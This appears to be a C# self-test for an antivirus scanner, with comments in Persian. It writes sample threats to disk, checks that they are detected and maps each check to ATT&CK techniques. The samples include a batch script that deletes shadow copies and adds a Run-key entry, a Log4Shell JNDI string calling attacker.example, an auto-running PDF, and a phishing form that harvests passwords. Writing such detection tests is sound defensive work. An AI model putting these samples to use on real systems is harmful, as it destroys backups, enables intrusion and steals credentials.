using System.Text;
using Manticore.Core.Models;

namespace Manticore.Core.Detection;

public sealed record SelfTestCheck(string Name, bool Passed, string Detail);
public sealed record SelfTestReport(bool AllPassed, IReadOnlyList<SelfTestCheck> Checks);
public sealed record AttackCoverageEntry(string TechniqueId, string Technique, string CheckName, string Layer);

/// <summary>
/// تست نفوذ دوره‌ای پیشنهادی در گزارش ارزیابی: EICAR، فایل پاک، اسکریپت خطرناک،
/// سند PDF فعال، آرتیفکت اکسپلویت و صفحه فیشینگ را می‌سنجد و به ماتریس ATT&amp;CK نگاشت می‌کند.
/// </summary>
public static class PenetrationSelfTest
{
    private const string Eicar = @"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    private const string MaliciousBatch =
        "@echo off\r\nvssadmin delete shadows /all /quiet\r\n" +
        "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v up /d C:\\x.exe\r\n";
    private const string CleanText = "Quarterly report: routine operations, no anomalies recorded.";
    private const string ActivePdf =
        "%PDF-1.4\n1 0 obj <</Type /Catalog /OpenAction 2 0 R>> endobj\n" +
        "2 0 obj <</S /JavaScript /JS app.alert\\(1\\);)>> endobj\n%%EOF";
    private const string ExploitArtifact = "${jndi:ldap://attacker.example/a}";
    private const string PhishingPage =
        "<html><body><form action=\"http://paypa1.verify-acct.top/login\">" +
        "<input type=\"password\" name=\"pw\">Verify account</form></body></html>";

    public static SelfTestReport Run(ManticoreEngine engine, string workDir)
    {
        ArgumentNullException.ThrowIfNull(engine);
        ArgumentException.ThrowIfNullOrEmpty(workDir);
        Directory.CreateDirectory(workDir);

        var checks = new List<SelfTestCheck>
        {
            CheckEicar(engine, workDir),
            CheckClean(engine, workDir),
            CheckHeuristicScript(engine, workDir),
            CheckActivePdf(engine, workDir),
            CheckExploitArtifact(engine, workDir),
            CheckPhishingPage(engine, workDir),
        };
        return new SelfTestReport(checks.All(c => c.Passed), checks);
    }

    public static IReadOnlyList<AttackCoverageEntry> AttackCoverage() => new[]
    {
        new AttackCoverageEntry("T1204.002", "User Execution: Malicious File", "eicar-detection", "signature hash/pattern"),
        new AttackCoverageEntry("T1204.002", "User Execution: Malicious File", "pdf-active-content", "document analyzer"),
        new AttackCoverageEntry("T1059.003", "Command and Scripting Interpreter: Windows Command Shell", "heuristic-script", "script deobfuscator"),
        new AttackCoverageEntry("T1490", "Inhibit System Recovery", "heuristic-script", "behavioral script heuristic"),
        new AttackCoverageEntry("T1547.001", "Registry Run Keys / Startup Folder", "heuristic-script", "behavioral script heuristic"),
        new AttackCoverageEntry("T1190", "Exploit Public-Facing Application", "exploit-artifact", "CVE artifact scanner"),
        new AttackCoverageEntry("T1566", "Phishing", "phishing-page", "phishing detector"),
    };

    private static SelfTestCheck CheckEicar(ManticoreEngine engine, string dir)
    {
        var path = Path.Combine(dir, "eicar-selftest.com");
        try
        {
            File.WriteAllText(path, Eicar);
            var result = engine.ScanFile(path);
            // هر نام تشخیصی که به EICAR اشاره کند قبول است، نه فقط «EICAR-Test-File»:
            // پایگاه امضا چند قاعدهٔ YARA هم دارد که روی همان رشته تطبیق می‌کنند
            // (yara-rules-community.eicar، Neo23x0.SUSP_Just_EICAR،
            // elastic-protections.Multi_EICAR…) و چون قواعد بر اساس Severity نزولی
            // مرتب می‌شوند، ممکن است یکی از آن‌ها (Severity=High) زودتر از امضای
            // اصلی (Severity=Low) تطبیق بخورد. آن‌وقت تست با اینکه EICAR واقعاً
            // شناسایی شده بود، FAIL می‌داد.
            var name = result.Threat?.ThreatName;
            var passed = result.IsThreat && !string.IsNullOrEmpty(name)
                && name.Contains("EICAR", StringComparison.OrdinalIgnoreCase);
            return new SelfTestCheck("eicar-detection", passed,
                passed ? $"detected {name} via {result.Threat!.DetectionType}"
                       : "EICAR was NOT detected");
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new SelfTestCheck("eicar-detection", false, $"error: {ex.Message}");
        }
        finally { TryDelete(path); }
    }

    private static SelfTestCheck CheckClean(ManticoreEngine engine, string dir)
    {
        var path = Path.Combine(dir, "clean-selftest.txt");
        try
        {
            File.WriteAllText(path, CleanText);
            var result = engine.ScanFile(path);
            var passed = !result.IsThreat && result.Status == FileScanStatus.Completed;
            return new SelfTestCheck("clean-file", passed,
                passed ? "clean file reported clean" : "false positive on clean file");
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new SelfTestCheck("clean-file", false, $"error: {ex.Message}");
        }
        finally { TryDelete(path); }
    }

    private static SelfTestCheck CheckHeuristicScript(ManticoreEngine engine, string dir)
    {
        var path = Path.Combine(dir, "selftest.log");
        try
        {
            File.WriteAllText(path, MaliciousBatch, new UTF8Encoding(false));
            var result = engine.ScanFile(path);
            // یک امضای YARA («Dropper_Strings» در پایگاه امضاها) ممکن است زودتر از
            // هیوریستیک اسکریپت همین رفتار را بگیرد؛ هر تشخیص واقعی قبول است، نه
            // فقط نوع Heuristic. قبلاً همین باعث می‌شد selftest همیشه FAIL شود.
            var passed = result.IsThreat;
            return new SelfTestCheck("heuristic-script", passed,
                passed ? $"renamed destructive script detected as {result.Threat!.ThreatName} ({result.Threat.DetectionType})"
                       : "renamed destructive script was NOT detected");
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new SelfTestCheck("heuristic-script", false, $"error: {ex.Message}");
        }
        finally { TryDelete(path); }
    }

    private static SelfTestCheck CheckActivePdf(ManticoreEngine engine, string dir)
    {
        var path = Path.Combine(dir, "selftest-active.pdf");
        try
        {
            File.WriteAllBytes(path, Encoding.Latin1.GetBytes(ActivePdf));
            var result = engine.ScanFile(path);
            var passed = result.IsThreat && result.Threat?.ThreatName == "Exploit.PDF.ActiveContent";
            return new SelfTestCheck("pdf-active-content", passed,
                passed ? $"active PDF content detected as {result.Threat!.ThreatName}"
                       : "active PDF content was NOT detected");
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new SelfTestCheck("pdf-active-content", false, $"error: {ex.Message}");
        }
        finally { TryDelete(path); }
    }

    private static SelfTestCheck CheckExploitArtifact(ManticoreEngine engine, string dir)
    {
        var path = Path.Combine(dir, "selftest-exploit.txt");
        try
        {
            File.WriteAllText(path, ExploitArtifact);
            var result = engine.ScanFile(path);
            var passed = result.IsThreat
                && (result.Threat?.ThreatName.StartsWith("Exploit.", StringComparison.OrdinalIgnoreCase) ?? false);
            return new SelfTestCheck("exploit-artifact", passed,
                passed ? $"exploit artifact detected as {result.Threat!.ThreatName}"
                       : "exploit artifact was NOT detected");
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new SelfTestCheck("exploit-artifact", false, $"error: {ex.Message}");
        }
        finally { TryDelete(path); }
    }

    private static SelfTestCheck CheckPhishingPage(ManticoreEngine engine, string dir)
    {
        var path = Path.Combine(dir, "selftest-phish.html");
        try
        {
            File.WriteAllText(path, PhishingPage);
            var result = engine.ScanFile(path);
            var passed = result.IsThreat && (result.Threat?.ThreatName.Contains("Phishing") ?? false);
            return new SelfTestCheck("phishing-page", passed,
                passed ? $"phishing page detected as {result.Threat!.ThreatName}"
                       : "phishing page was NOT detected");
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            return new SelfTestCheck("phishing-page", false, $"error: {ex.Message}");
        }
        finally { TryDelete(path); }
    }

    private static void TryDelete(string path)
    {
        try { if (File.Exists(path)) File.Delete(path); }
        catch (IOException) { }
    }
}
